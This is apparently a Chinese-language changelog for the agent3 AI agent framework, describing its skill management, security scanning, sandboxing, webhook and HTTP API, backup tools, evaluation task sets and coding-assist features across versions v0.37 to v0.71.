- **技能格式**：与 Hermes 相同——`<skill>/SKILL.md`（YAML frontmatter `name` 必填且匹配 `[a-z0-9][a-z0-9_-]{0,63}`、`description` 必填；正文 + `references/` `scripts/` 等附属文件）。安装以 frontmatter `name` 作为目录名（兼容 Hermes 里目录名与 name 不一致的 11 个技能）。
- **`agent3 skills` 管理命令**：`list`（已安装 + manifest 状态）、`inspect <name>`（digest/来源/文件）、`audit [name]`（frontmatter/凭据/符号链接/重复内容与相似名称，有 error 退出 1）、`uninstall <name>`（归档到 `.archive/<name>-<ts>/`，可恢复）、`restore <name>`、`update <name>`（按 manifest 记录的源重装）。
- **`agent3 skills search [query] [--source DIR ...] [--limit N] [--json]`**：在用户技能库 `~/.agent3/skills`、内置 `skills/` 及额外 `--source`（如 `--source ~/.hermes/skills`，可直接复用 Hermes 技能）里按 name/description/tags/正文做 AND 搜索；损坏的 SKILL.md 跳过。
- **`agent3 skills install <dir|SKILL.md|URL|git> [--force] [--target home|self] [--json]`**：本地目录、`SKILL.md` HTTP(S) URL（20s 超时、2MB 上限）、git URL（浅克隆、`#subdir=path`）安装到用户技能库（默认 `~/.agent3/skills`）或默认 harness（`skills/`）；原子 staging + `os.replace`，拒绝符号链接，上限 200 文件 / 5MB，文件权限 0644；已存在需 `--force`（整目录替换）；远程/归档源记录在 manifest 供 `update` 重拉。
- **自动装载**：每次 `TurnEngine.workspace_for` 会把 `~/.agent3/skills` 叠加进会话工作区 `skills/`（只补缺失文件，不覆盖内置文件与 agent 自己改过的文件）→ **新会话和现有会话下一轮自动可见，不需要重启网关**；工作区指纹变化会触发下一轮重建 agent 以刷新 skills 索引。
- **`agent3 plugins validate [PATH] [--json]`**：静态校验（**不执行插件代码**）`plugin/*.py` 语法、入口（`register(api)` / `HOOKS` / `pre_tool_use` 等）、字面量事件名（`api.on(...)`/`HOOKS` 只允许 `PreToolUse`/`PostToolUse`/`UserPromptSubmit`）以及 `hooks.json`（事件名、matcher 正则、非空 hooks、`type=command`、command、timeout>0）；空工作区（只有 `plugin/README.md`）给警告并通过。
- **实机探针**（无模型费用）：`agent3 skills search pdf --source /root/.hermes/skills` 命中 5 个 Hermes 技能；安装 `arxiv`（2 文件/14703 字节）→ 新工作区 `skills/` 自动出现；再装 `grounded-citations` → 同会话 `workspace_for` 后指纹变化、技能列表增加；`plugins validate /data/agent3/self` 返回 0 并提示无插件。

### 安全产品面：依赖漏洞扫描 + 审批历史建议（v0.37.0）
- **`agent3 security scan [--requirements FILE] [--offline] [--refresh] [--fail-on any|low|medium|high|critical|none] [--cache FILE] [--json]`**
  - 默认扫描当前解释器已安装包（`importlib.metadata`），或 `--requirements` 里的 `name==version` 行（只发包名+版本到 `https://api.osv.dev`，不传源码/凭据）；先 `querybatch` 再拉 `/v1/vulns/{id}` 详情（summary/severity/fixed/aliases）。
  - 结果缓存在 `~/.agent3/cache/osv.json`（0600，`$AGENT3_OSV_CACHE` 可改）；重复扫描命中缓存零网络请求；`--offline` 只用缓存，**缓存缺失的包记为未扫描（exit 2，不代表安全）**；发现漏洞按 `--fail-on` 阈值 exit 1。
  - 实机：`requests==2.25.0` + `urllib3==1.26.4` → OSV 返回 30 条（high=8 / medium=7 / unknown=15，31 次在线请求）；`--offline` 同结果（cache_used=true，0600）。
- **`agent3 approvals review [--output gateway_runs] [--min-count 3] [--since-days 0] [--whitelist ...] [--json]`**
  - **只读**挖掘 `sessions/*/events.jsonl` 的 `kind=approval` 事件，按工具聚合人工批准 / 自动 / 拒绝 / 超时 / 无通道；建议规则：人工批准 ≥ min_count 且 0 拒绝/0 超时/0 无通道且不在现有白名单；有拒绝/超时/无通道的工具列为“不建议”；**不修改任何配置/策略**，输出提示人工核对参数范围并在真实 IM 验证。
  - 实机（生产 `gateway_runs`，只读）：16 会话 / 99 条 approval 事件，仅 `execute`（人工 46 / 自动 50 / 超时 3）；因已有超时且已在白名单 → 无新增建议。
- **Hermes vault / secrets / iron-proxy 评估结论（不直接借，iron-proxy 后置）**：Hermes `vault_*` 是浏览器自动填充用的加密凭据库（Fernet + profile/keychain/portal 依赖，模型只见 opaque handle），不适配 agent³ 的 provider/IM 凭据面（当前已用 env + `providers.yaml`/`paired.json`/`a2a_token` 0600 + `${VAR}` + guard 脱敏 + secret scan）；`secret_sources/`（Bitwarden/1Password/command，约 2,000 行 + 外部 SDK）暂不需要；`iron_proxy.py`（966 行，依赖外部 `ironsh/iron-proxy` 二进制 + TLS 拦截 CA + 管理 token）属 P3 真沙箱/内核级 egress 范畴，后置。
- 测试：`tests/test_security_approvals.py` 5 项（requirements 解析/缓存；OSV mock transport 在线→缓存→离线→refresh；CLI 退出码 0/1/2 与 JSON；审批聚合/过滤/建议/慎用；CLI 输出）。

### 压缩策略（v0.38.0）
- `AGENT3_COMPACT_PROFILE` 三档预设（单字段 env 仍可覆盖）：
  - `balanced`（默认，= 生产现参数）：阈值 150000 字符 / 保留 8 条 / 尾部 60000 / 摘要 2000 / 分块 120000
  - `aggressive`：80000 / 4 / 30000 / 1500 / 60000（更早折、更省尾部上下文）
  - `conservative`：300000 / 12 / 120000 / 2500 / 160000（保留更多原文，成本更高）
  - `AGENT3_COMPACT_CHARS=0` 仍可完全关闭；未知 profile 回退 balanced 并**显式告警**（`doctor` 标 WARN，不静默降级）。
- `agent3 doctor` 新增 `compaction` 检查（打印生效 profile 与五个阈值）；`/compact` 回复带当前策略（如 `策略 aggressive`）。
- **deepagents summarization 中间件评估（保留默认，不做主路径）**：直读 deepagents 0.7.58 `graph.py:962/1049` 默认给主 agent 注入 `create_summarization_middleware(model, backend)`（token 比例触发/keep、历史 offload 到 backend、`ContextOverflowError` 兜底）。与我们的外层压缩分工：**外层按字符确定性折叠**（持久化 `messages.jsonl`、归档 `messages.archive.jsonl`、零额外上下文预算、`/compact` 可控，阈值 150k 字符 ≈ 50k tokens 早于 128k 上下文触发）作为主路径；deepagents 的图内 summarization 作为真溢出兜底保留，未接它的 `compact_conversation` 工具（避免与 `/compact` 重复/双摘要）。（依据为源码直读，未做双摘要真实触发对比评测。）

### 目标 / 循环 / Webhook（v0.39.0）
- **`/goal [目标]`**（别名 `/目标`）：每会话持久目标存 `sessions/<dir>/goal.json`（0600，重启保留）；`/goal` 查看（含已持续轮数/设置时间）、`/goal <文本>` 设置/更新（≤2000 字）、`/goal clear`（`done`/`完成`）清除。每个正常回合把 `[当前目标] <text>（…已持续 N 轮…）` 注入用户消息（与 hook 注入并列），并自动累计轮数；无目标时提示词完全不变。
- **`/loop <schedule> | <提示词>`**（别名 `/循环`）：复用 cron 语义（`every 30m`、`daily 09:00`、`once 2026-12-31 09:00`、`0 9 * * 1-5`）在当前会话创建 `CronJob`（绑定 channel_id + subject，触发时由现有 cron loop 把回答推送回聊天）；支持 `|` 或按空格自动切分 schedule；管理用 `agent3 cron list/remove`。
- **HTTP Webhook**（`agent3 gateway --webhook-port 9920 [--webhook-host 127.0.0.1] [--webhook-token-file …] [--webhook-session webhook:default]`；默认**不开**、不改生产 systemd）：`POST /webhook`，`Authorization: Bearer <token>` 或 `X-Webhook-Token`；body `{"prompt": "...", "session": "qq-main:...", "wait": true}`（`session` 缺省用 `--webhook-session`；`wait:false` 返回 202 后台跑）。token 必填（无匿名），缺失时自动生成到 `~/.agent3/webhook_token`（0600，`$AGENT3_WEBHOOK_TOKEN`/`$AGENT3_WEBHOOK_TOKEN_FILE` 可覆盖），**不写日志不回显**；默认仅监听回环；`switch.paused()` 时返回 503 不执行；请求体 ≤64KB、prompt ≤20000 字；返回 `{ok, session, answer, elapsed_s}`（失败 500 只给异常类型名）。
  - Webhook 走同一 processor/engine（per-session lock、ledger、history、审批策略），是**操作员入口**；对外暴露必须加 TLS 反代/防火墙。
- **实机探针（零模型费用）**：假 OpenAI 端点 + 真 Agent3Processor + WebhookServer：无 token 401；带 token 200 返回 `WEBHOOK_REAL_OK`，假模型收到 `[当前目标] GOAL-XYZ`、`goal.json` 0600 且轮次=1；真 ChannelManager+FakeChannel 走 `/goal`、`/goal` 查询、`/loop every 30m | 汇报进度` → 生成 cron 任务（session=qq-main:u1, channel=qq-main，下次 08:45）。

### 运维 CLI（v0.40.0）
- **`agent3 backup [--home …] [--output FILE] [--with-runs DIR]… [--include-cache] [--include-secrets] [--json]`**
  - 备份 `~/.agent3`（+可选 runs 目录的 sessions/ledger）到 zip，内含 `MANIFEST.json`（每个文件的 sha256/size/mode + skipped 列表），并写同目录 `.sha256` sidecar（sha256sum 格式）。默认跳过 `cache/`、`backups/`、符号链接及 token 文件（`a2a_token`/`webhook_token`/`.env`），`--include-secrets` 才含；archive 一律 **0600**（providers/config 可能含 API key，输出会提示）。
- **`agent3 import ARCHIVE [--home …] [--runs-dir DIR] [--sha256 HEX] [--force] [--dry-run] [--json]`**
  - 先校验 archive sha256（`--sha256` 或 sidecar），再校验 `MANIFEST` 内每个文件 sha256/size；拒绝绝对路径/`..`/反斜杠；`runs/...` 条目在未给 `--runs-dir` 时跳过并计数；目标已存在文件默认**拒绝**（`--force` 才覆盖）；`--dry-run` 只校验并报告；恢复时 token 文件强制 0600。
- **`agent3 logs [--output DIR] [--session KEY] [--kind K]… [--limit 50] [--since-minutes N] [--grep TEXT] [--json]`**：聚合各 session 的 `events.jsonl`（按 ts 排序/过滤，显示 session 标签）；**`agent3 status [--output DIR] [--home DIR] [--json]`**：版本/模型/暂停开关/cron 数量与下次触发/会话数/ledger 总计与今日；**`agent3 usage [--output DIR] [--days 7] [--session K] [--model M] [--json]`**：按日/按模型/按会话聚合 turns/tokens/cost/tools/errors。
- **`agent3 prompt-size [--workspace DIR | --session KEY --output DIR] [--message TEXT] [--top N] [--json]`**：离线字节分解 = `compose_system_prompt(workspace)` + 历史消息（按角色）+ `/goal` 注入 + 用户消息 + workspace 文件体积排行；明确列出未计入项（工具 schema、固定工具提示、Hindsight recall、deepagents 内置提示）。
- **`agent3 completion bash|zsh|fish`**：从 `_COMMANDS` 生成子命令补全脚本。
- **评估（`profile`/`worktree`/`checkpoints`，不实现）**：agent³ 每个会话已有独立隔离的 `sessions/<hash>/workspace`（各自 systemprompt/skills/plugins/sub_agents）与独立历史/目标/归档，无需 git worktree/checkpoint 做会话隔离；多 profile 会引入第二套凭据/配置命名空间与「哪套生效」歧义，优先级低（P3）。已记账于 PLAN。
- **实机读数（生产 `gateway_runs`，只读）**：status → v0.39.0 / model deepseek-flash / cron 2 / sessions 16 / turns 66 / cost ¥84.3003 / today 62；usage --days 1 → 66 turns（deepseek-flash 64、deepseek-chat 2）；backup `--home /root/.agent3` → 3 files 2253 B、skip `a2a_token`、archive/sidecar 0600、校验和 verified；import 到临时 home 恢复 3 文件；prompt-size 真实会话 `a2a:vworldinj-probe-20261231-0349` 总 15789 B（system 2099 / history 13685(31 msgs) / msg 5）。

### 媒体与桌面工具（P3 起步，v0.41.0）
- **`transcribe_audio(path, language?)`**（`tools/stt.py`）：OpenAI 兼容 `/audio/transcriptions` multipart；配置 `AGENT3_STT_API_KEY/BASE_URL/MODEL` > provider `$AGENT3_STT_PROVIDER`（默认 `openai`，读自有 provider 注册表）；≤25MB，文件缺失/空/超限/HTTP 错误都有明确报错；只发音频+模型名，不记录密钥。
- **`generate_video(prompt, image_url?, duration?, aspect_ratio?, resolution?, model?, …)`**（`tools/video.py`）：OpenAI 兼容 `/videos` 异步任务（创建→轮询 `/videos/{id}`→`/videos/{id}/content` 或 `data[].url` 下载），结果存 `videos/video-*.mp4` 并返回 `MEDIA:<path>`；配置 `AGENT3_VIDEO_API_KEY/BASE_URL/MODEL/POLL_INTERVAL/TIMEOUT` > provider `$AGENT3_VIDEO_PROVIDER`（默认 `openai`，未配模型要求显式 `AGENT3_VIDEO_MODEL`）；失败状态/超时/空内容分别报错。二者随 substrate 默认注册（`stt`/`video` 开关），并在系统提示追加对应说明。
- **`computer_use(action, params?, screenshot_path?)`**（v0.85.0 起为内置插件 `src/agent3/builtin_plugins/computer_use.py`）：优先使用 `cua-driver` Python SDK（`CuaDriver.create()` + `call_tool`，v0.84.4 起；`AGENT3_CUA_SDK=0` 强制 CLI），未装 SDK 时回退 CLI `cua-driver`（`AGENT3_CUA_DRIVER` → PATH → `~/.hermes/tools/cua-driver-*/cua-driver`）执行桌面动作（list_apps/list_windows/get_window_state/click/type_text/…）；**默认不注册**，需 `AGENT3_PLUGIN_TOOLS=1` + `AGENT3_COMPUTER_USE=1`（旧 `substrate.computer_use=True` 不再注册）；`screenshot_path` 相对路径解析到 workspace 内、拒绝越界；返回 `MEDIA:<path>`。daemon 未启动时给出 `cua-driver serve` 明确提示，**不自动启动**。
- **安全**：`SecurityPolicy` 新增 `computer_use` 规则——`strict` 直接 DENY；`standard`/`system` 一律 ASK（走审批通道）；`off` 才 ALLOW（已有显式开关）。

### `claude_code` — Claude Agent SDK（v0.88.0 内置插件）

- 内置插件：`src/agent3/builtin_plugins/claude_code.py`；注册工具 `claude_code`；**默认不注册**，需 `AGENT3_PLUGIN_TOOLS=1` + `AGENT3_CLAUDE_CODE=1`；可选依赖 `pip install 'agent3[claude]'`（`claude-agent-sdk`，wheel 自带 Claude Code CLI）懒加载。
- 复用 agent³ 自己的 provider 配置：读取 `providers.resolve_model_spec` 后注入子进程 `ANTHROPIC_BASE_URL` / `ANTHROPIC_AUTH_TOKEN`（或 `ANTHROPIC_API_KEY`）/ `ANTHROPIC_MODEL`；Anthropic provider 走原生端点，DeepSeek 走官方 Anthropic 端点 `https://api.deepseek.com/anthropic`（provider 字段 `anthropic_base_url`）；纯 OpenAI 兼容上游没有 Anthropic 端点时明确报错。
- 工具参数：`task`（必填）、`cwd`（必须在 workspace 内）、`model`、`max_turns`、`max_budget_usd`、`timeout`、`allowed_tools`（默认 `Read,Write,Edit,Bash`）、`permission_mode`（默认 `dontAsk`，禁止 `bypassPermissions`）、`resume`。默认 `setting_sources=[]`、`strict_mcp_config=True`，避免加载工作区/用户 hooks 与 MCP；返回 session_id、tokens、Claude SDK 报告费用和 agent3 价表估算费用。
- 安全：`SecurityPolicy` 对 `claude_code`：`strict` DENY；`standard`/`system` ASK；`off` ALLOW。
- **实机探针**：本机发现真实 driver `/root/.hermes/tools/cua-driver-0.52.0-linux-x64/cua-driver`；无 DISPLAY 且 daemon 未启动 → 报 `cua-driver daemon is not running; start it with: … serve`（真实宿主未做 GUI 动作验收，已如实标注）；假 HTTP 端点验证 STT（`实时转写成功`）与视频（轮询→下载 mp4 210 bytes）契约；`tests/test_media_cua.py` 6 项覆盖上述路径与安全矩阵。

### 沙箱执行（opt-in，v0.42.0）
- **`AGENT3_SANDBOX=1`**（或 `DeepAgentsSubstrate(sandbox=True)`）：`execute` 的每条命令都经 `unshare --user --map-root-user --mount --pid --fork --uts --ipc --net --mount-proc` 进入全新命名空间；先把 `/` remount 为只读，再把 workspace 与 `AGENT3_SANDBOX_RW`（冒号分列表）bind-mount 为可写；`HOME`/`TMPDIR` 指向 workspace。
- **实测隔离效果**（本机真实 unshare）：workspace 写入成功（宿主可见）；`/tmp/x` 写入失败 `Read-only file system`；外网 socket `connect_ex(1.1.1.1:80)=101`（无网卡/无路由）；`/etc/hostname` 仍可只读查看（如实限制）。
- **失败关闭**：启动时检测 `unshare --user --map-root-user`，不可用则抛错拒绝执行（不会静默退回非沙箱）；`agent3 doctor` 新增 `sandbox` 检查（disabled / enabled / WARN 不可用）。
- **未做边界（如实标注）**：只读宿主文件系统仍可读；`/dev` 设备节点未屏蔽；内核漏洞不在防护内；不改宿主机 nftables/内核态 egress，生产默认**未启用**（仍需显式 `AGENT3_SANDBOX=1`）。
- 测试 `tests/test_sandbox.py` 6 项（包装/参数/extra_rw；不可用 fail-closed；substrate 接线含 strict 保留无 shell FilesystemBackend；真实命名空间隔离；doctor 检查）。

### HTTP API / serve / webapp / 桌面 App 评估（v0.43.0）
- **`agent3 serve [--host 127.0.0.1] [--port 8770] [--token T] [--model M] [--security …] [--yes] [--output runs/serve]`**
  - OpenAI 兼容：`GET /health`（免认证探活）、`GET /v1/models`、`POST /v1/chat/completions`（`messages` 取最后一条 user + 可选 system 前缀 `[client system]`；`stream:true` 返回 SSE 分帧但内容是**完成后一次性 delta**，非逐 token 流式）；原生：`POST /api/turn {session?, message}`、`GET /api/sessions`、`GET /api/info`。
  - 会话：`X-Agent3-Session` 头或 `session` 字段（默认 `serve:default`，正则 `^[\w:.,@+=/-]{1,200}$`），与 IM 会话共享历史/ledger。
  - 鉴权：配置 token 后 `Authorization: Bearer <token>` 或 `X-Agent3-Token`；**非回环地址无 token 直接拒绝启动**；默认回环且无 token 才开放。
  - 审批：无交互通道，**默认 fail-closed**（被 ask 的工具会被拒），显式 `--yes` 才自动批准；`switch.paused()` 时 503；请求体 ≤256KB、prompt ≤100k 字；错误只回显异常类型名。
- **webapp**：已有 `agent3 web`（单页聊天 UI + 审批按钮 + 轮询 /api/state）；本版 `serve` 作为外部/程序化 API 面补充，二者共用 processor/TurnEngine。**桌面 App 评估：不实现**（需 Electron/Tauri GUI 构建与分发签名，本服务器无 GUI 工具链；CLI/TUI/`web`/`serve`/ACP 已覆盖桌面客户端接入面，Hermes 桌面客户端也走同类 serve 后端）。**多平台实测：用户明确取消（2026-12-31 "多平台实测不搞"）**，仅保留 QQ 生产验证；octop 的其余渠道实现保留但不做实测验收。
- **真机探针（零模型费用）**：假 OpenAI provider + 真 Agent3Processor + serve_api：`/health` 200；无 token `/api/info` 401；`/v1/models` → local/fake；`/v1/chat/completions` 200 返回 `SERVE_REAL_OK`（假模型收到 `hello serve`）；SSE 2 chunks + `[DONE]`；`/api/sessions` turns=2；`api:probe` 历史文件已落盘。
- 测试 `tests/test_serve_api.py` 3 项（health/auth/models/info/sessions；chat 非流式/stream/原生 turn/校验 400/413/500/paused 503；启动 token 规则 + CLI 接线）。

### 评测集 v2：30 题（v0.44.0）
- `evals/tasks/` 共 **30 题**（原 5 题 + 新增 25 题），每题目录含 `task.json`（domain/prompt）、`files/`（工作区输入）、`check.py`（`python3 check.py <ws>` 输出 JSON `{n_passed,n_criteria,all_pass}`）、`reference/`（金标准答案，不进 rollout 工作区）。
- 新题覆盖能力边缘：代码修复与泛化（intervals 边界/解析器转义/多文件计费重构/semver 预发布/cart+tax 双 bug）、台账与精确舍入（发票舍入/退款封顶/借贷不平/多表净收入）、数据工程（CSV join/去重优先级/单位精度/嵌套汇总/重复节省）、日志与时区（UTC 窗口/Asia-Shanghai 分桶）、文本抽取（邮件链/发票行/markdown 转义管道）、规划与约束（调度最大利润/最短路必经点/决策矩阵/策略 deny-first）、配置优先级与 `${VAR}` 展开等；含 planning/cognition 对照候选题（domain=planning）。
- **本地自检（零模型费用）**：`python3 evals/verify_tasks.py` 对全部 30 题断言「空工作区必不过 + reference 必满分」→ `tasks=30 failed=0`；单测 `tests/test_eval_tasks.py` 固化同一不变量（并断言 30 题与 8 个 domain 覆盖）。
- **base 基线实测（2026-12-31，deepseek-flash）**：30 题 2,654,788 prompt + 87,270 completion tokens，按 (1,4)¥/M = **¥3.0039**；原始 28/30，2 个失败均为题目缺陷（`dedupe-precedence` 参考答案按 RULES 应为 R-6=4.10；`decision-matrix-eval` prompt 未限定元素形状，base 决策内容全对）→ 修题后重新判分 **30/30**（结果 `evals/results/eval-v2-base-20261231.json`）。**结论：base 全过 → 无 headroom，30 题降为回归集**；下一步需新增更难的 v3 题层（零成本写题+grader 自检 → 小批量付费基线）才能度量 Harness²/cognition 收益。

### 评测集 v3：难题层 6 题（v0.45.0）
- 背景：v2 的 30 题 base(deepseek-flash) 全部通过 → 无 headroom，降为回归集；v3 新增 6 道 `tier: "hard"` 题，全部落在需要多步状态/精确算术/约束搜索/权威冲突消解的能力边缘：
  - `hard-ledger-audit`（ledger）：乱序多币种台账，void 先行剔除→按 seq 去重→冲销引用已保留行→逐行 HALF_UP→账户绝对净值排序。
  - `stateful-inventory-replay`（data）：28 条事件 FIFO 批次、到期损耗、预留池与缺口销售状态机，输出 6 个金额/数量聚合。
  - `multi-bug-suite`（code）：三模块联动修复（Unicode NFKC+尾部标点归一化、LRU get/put 刷新与淘汰、Decimal 分组汇总且不修改输入），隐藏断言 6 项。
  - `long-context-supersession`（text）：决策日志含引用旧结论、PROPOSAL/REJECTED/附录假设等干扰，须按「最新 DECISION/AMENDMENT 生效」求出 7 个契约字段与年度总额（含返利舍入）。
  - `dual-machine-schedule`（planning）：10 个作业双机、机器资格、前置依赖、截止期，需搜索最优解（optimum profit=219），checker 重算最优并验证可行性与最优性。
  - `dst-business-hours`（logs）：America/New_York 2026 DST 切换、周末排除、按整分钟统计营业时段重叠。
- 自检（零模型费用）：`python3 evals/verify_tasks.py` → `tasks=36 failed=0`；`tests/test_eval_tasks.py` 断言 36 题、8 domain、6 道 hard-tier。
- **base 基线实测（2026-12-31，deepseek-flash）**：693,342 prompt + 32,665 completion tokens = **¥0.8240**；**6/6 全过**（每道 criteria 满分）。轨迹显示模型会自写 `scripts/*.py` 并经 `python3` 执行，因此纯多步算术/约束题不构成区分度 → v3 同样无 headroom，并入回归集（结果 `evals/results/eval-v3-hard-base-20261231.json`）。下一步改测效率（tokens/步骤数）或换题型，而非继续堆同类计算题。

### 仓库约束与门禁
- `AGENTS.md`：硬规则（动手前跑基线、必须补测试、`pytest` 全绿 + `ruff` 才可提交、双远端推送、安全红线只能加严、
  禁 `--no-verify`/改门禁/删测试/写凭据/force push）。
- `.githooks/pre-commit`（`bash scripts/install-hooks.sh` 启用，已设 `core.hooksPath=.githooks`）：提交前跑
  `pytest -q`（按 pyproject `testpaths` 同时收集 `tests/` 与 `third_party/harness2/tests`，口径一致）+ `ruff check src tests` + staged diff 密钥扫描，任一失败拒绝提交。
- `.github/workflows/ci.yml`：push/PR 跑 `ruff` + `pytest -q --cov=agent3`（与本地 pre-commit 同为仓库根全量口径）。
- `tests/conftest.py` 把 `src/` 与 `third_party/harness2` 塞进 `sys.path`，所以裸 `pytest -q`（仓库根，收集 `tests` + `third_party/harness2/tests`）也能跑；只跑 `pytest -q tests` 时只统计自研测试（当前 626 vs 根目录 696）。
- `tests/test_guardrails.py`：守门测试 —— AGENTS.md/hook/CI 存在、system 模式的 deny/ask 底线与 standard 限制不可被悄悄放宽。
- 运行时数据（`gateway_runs/` 等）从 git 移除并 gitignore。

### 对话记录持久化：Hindsight sessions 为主（v0.64.0 起 SQLite 镜像已退役）
- 新会话的 user/assistant 回合在 `TurnEngine` 结束时追加到 **Hindsight sessions**（`infra/hindsight_sessions.py` → `sessions.append_session`）；`session_search` / `session_read` 在配置了 `--memory-bank` 时优先走 Hindsight `sessions.search_sessions` / `list_session_turns`。
- JSONL 仍是每会话追加式原始日志（`messages.jsonl` / `transcript.jsonl` / `messages.archive.jsonl`，人可读、可导出，也是 Hindsight 不可用时的 fallback）。
- SQLite `conversations.db` 不再写入；`infra/convdb.py` 仅保留读取旧库和 `agent3 sessions reindex` 迁移用途。

### 编码辅助：写入后 lint + 读写防护 + fuzzy patch（v0.65.0）
对齐 Hermes 的 file_operations_lint / file_tools_read_tracking 基础层：
- `core/coding_assist.py`：LangChain 中间件
  - 成功写完 `write_file`/`edit_file`/`patch` 后，进程内语法检查 `.py`（ast）、`.json`、`.yaml/.yml`（PyYAML 可选）、`.toml`（tomllib），错误追加到工具结果 `[agent3 lint] …`，模型下一轮立刻看到
  - `read_file` 记录文件 mtime+size；对已存在文件 `edit_file`/`patch` 前必须读过，否则拒绝（`Blocked by agent3 coding guard: … read_file first`）
  - 文件在读过之后被外部修改 → 拒绝写入并提示重新读（stale-write guard）
  - 开关：`AGENT3_CODE_GUARDS=off` 关读写防护，`AGENT3_CODE_LINT=off` 关 lint
- `tools/patch.py`：新增 `patch(file_path, old_string, new_string, replace_all=False)` 工具（加入 security FILE_TOOLS 与 execute_code RPC 白名单）：exact → 行尾空白容忍 → 缩进容忍三级匹配；多匹配需 `replace_all`；原子写并保留原文件权限
- substrate 默认启用（`coding_assist=True`），每会话中间件独立跟踪读写状态

### 编码上下文注入（v0.66.0）
对齐 Hermes 的 `agent/coding_context.py`（prompt 注入版）：
- `core/coding_context.py`：`collect_coding_context(workspace)` 检测代码工作区（项目清单/`AGENTS.md`/`CLAUDE.md`/`.cursorrules`/git 仓库），读取根目录上下文文件（每文件 ≤6k 字符、总计 ≤12k 截断）
- 包管理器推断：`uv.lock/poetry.lock/Pipfile.lock`、`pnpm/yarn/bun/package-lock`、Cargo/go/pip
- 验证命令提取：`package.json` scripts（test/lint/typecheck/check/build/fmt…）、`Makefile` 同名 target、Python（pyproject pytest/ruff）、Go（go test ./...）、Rust（cargo test），最多 8 条
- git 状态（`git status --short --branch`，2.5s 超时）
- 渲染为 `## Coding workspace context` 块注入系统提示（`build_system_prompt(coding_context=…)`）；substrate 默认 `coding_context=True`

### 编码能力 P1：`delegate_task` 批量并行 + output_schema（v0.67.0）
对齐 Hermes delegate_task：
- 新工具 `delegate_task(tasks=[{goal, context?, role?, output_schema?}, …] | goal=…)`
  - 最多 5 个任务，线程池并行执行（并发默认 3，`AGENT3_DELEGATE_MAX_CONCURRENT`，上限 4），结果按输入顺序返回
  - 每个子任务独立上下文（只收到自己的 goal/context，不继承父对话），共享工作区与安全策略（子代理同样过安全审批）
  - 嵌套深度上限 `AGENT3_DELEGATE_MAX_DEPTH`（默认 2）
  - `output_schema`（JSON Schema）：要求子代理只输出 JSON，工具提取并校验（无 jsonschema 依赖时退回内置 type/required/properties/items/enum 子集校验）；失败标记 `(failed)` 不影响其他任务
- 返回格式：`delegate_task: N/M task(s) succeeded (concurrency 3, Xs)` + 每任务 `## task i (ok|failed) goal` + 截断结果（4000 字符）
- 系统提示增加 `## Delegation (delegate_task)` 说明
- 已知限制：子代理模型调用产生的 token 尚未计入父回合 usage

### 编码能力 P2：终端/进程交互增强（v0.68.0）
- `process_start(command, name="", cwd="", pty=False)`：新增 `cwd` 与 `pty`；PTY 用 `pty.openpty()` 分配伪终端，后台线程把 master 输出泵到日志
- 新增 `process_send(pid, text, newline=True)`：向运行中进程写入 stdin（PTY 写 master 并发送 `\r`；普通进程写 stdin pipe）
- 新增 `process_wait(pid, timeout=10)`：等待退出并返回 exit code（进程对象不在内存时退化为存活性轮询、提示 exit code 未知；timeout 上限 60s）
- `process_kill` 改为先 `killpg(pid)` 再退回 `kill(pid)`，覆盖进程组
- 工具清单变为 6 个：start / list / output / send / wait / kill

### 编码能力：外部 shell linter 自动反馈（v0.69.0）
- 写入/编辑/补丁后，若进程内语法检查通过，则调用 PATH 上可用的外部 linter：
  - `.py` → `ruff check --no-fix --output-format concise`（PATH 无 ruff 时可退回当前解释器 `python -m ruff`）
  - `.go` → `go vet ./...`（从文件向上找 `go.mod`）
  - `.js/.jsx/.ts/.tsx` → `eslint --format unix`（仅 PATH 上的，不执行项目内 node_modules 二进制）
  - `.sh` → `shellcheck -f gcc`；`.rb` → `ruby -c`；`.rs` → `cargo check`（向上找 `Cargo.toml`）
- 输出最多 15 行，作为 `[agent3 shell lint]` 追加进工具结果，模型立即看到；默认超时 10s（`AGENT3_SHELL_LINT_TIMEOUT`，上限 60s）；`AGENT3_SHELL_LINT=off` 可关闭；超时会返回 timeout 提示
- 未安装对应 linter 时静默跳过，不影响回合；不执行项目本地二进制
- 未做：LSP（诊断/跳转）层

### 编码能力：LSP 诊断层（v0.70.0）
- 新增 `core/lsp_client.py`：零第三方依赖的 stdio LSP JSON-RPC 客户端（Content-Length 帧、请求超时、push `publishDiagnostics` 与 pull `textDocument/diagnostic` 双支持、服务端请求自动应答、按 workspace+命令缓存会话、失败/超时静默降级）
- 自动探测 PATH 上的语言服务器：`.py` → `basedpyright-langserver --stdio` / `pyright-langserver --stdio` / `pylsp`；`.go` → `gopls`；`.ts/.tsx/.js/.jsx` → `typescript-language-server --stdio`；`.rs` → `rust-analyzer`；`.c/.cpp/.h` → `clangd`；可用 `AGENT3_LSP_SERVER` 覆盖命令
- 写入/编辑/补丁后（与进程内 lint、外部 shell lint 同一路径）把诊断以 `[agent3 lsp]` 追加进工具结果（最多 15 条），`AGENT3_LSP=off` 关闭，`AGENT3_LSP_TIMEOUT`（默认 4s）/`AGENT3_LSP_INIT_TIMEOUT`（默认 5s）
- 可选依赖 `lsp = ["basedpyright>=1.40"]`（本机已装并实测：`x: int = "not an int"` → `ERROR ... [reportAssignmentType]`，0.82s）
- 无语言服务器时静默跳过，不影响回合
- 会话回收（v0.79.1）：会话按 `(server 命令, workspace)` 缓存，而每个 eval rollout 都是新 workspace —— 以前每次执行都会新建一个服务器且永不关闭（basedpyright 还会留一个 node 子进程）。现在 `close_lsp_sessions(workspace)` 可按 workspace 定点关闭（无参仍全关，并注册 `atexit`），`LspSession` 用 `start_new_session` 独立进程组、关闭超时后 `killpg` 整组，`Agent3EvalAdapter.execute` 的 `finally` 里关掉该 rollout 的会话

### 替换 Hermes 的 2/3/4/9 项补齐（v0.71.0）
- **浏览器持久登录态**：`BrowserSession` 默认使用 `~/.agent3/browser_profile/storage_state.json`（`AGENT3_BROWSER_PROFILE` 可改路径；`AGENT3_BROWSER_EPHEMERAL=1` 回到一次性会话）。启动时把 storage_state 注入 context，关闭时回写（文件 0600、目录 0700）；Cookie/localStorage 跨网关重启保留。
- **入站媒体**：`save_inbound_attachments` 保存图片/语音/文件到 `<session>/images|audio|files/`（50MB 上限、同内容去重、音频按 mime/文件名定后缀）；网关提示改用对应工具（图片 `vision_analyze`、语音 `transcribe_audio(path=...)`、文件 `read_file`/代码工具）。语音消息不再因无文本被丢弃。
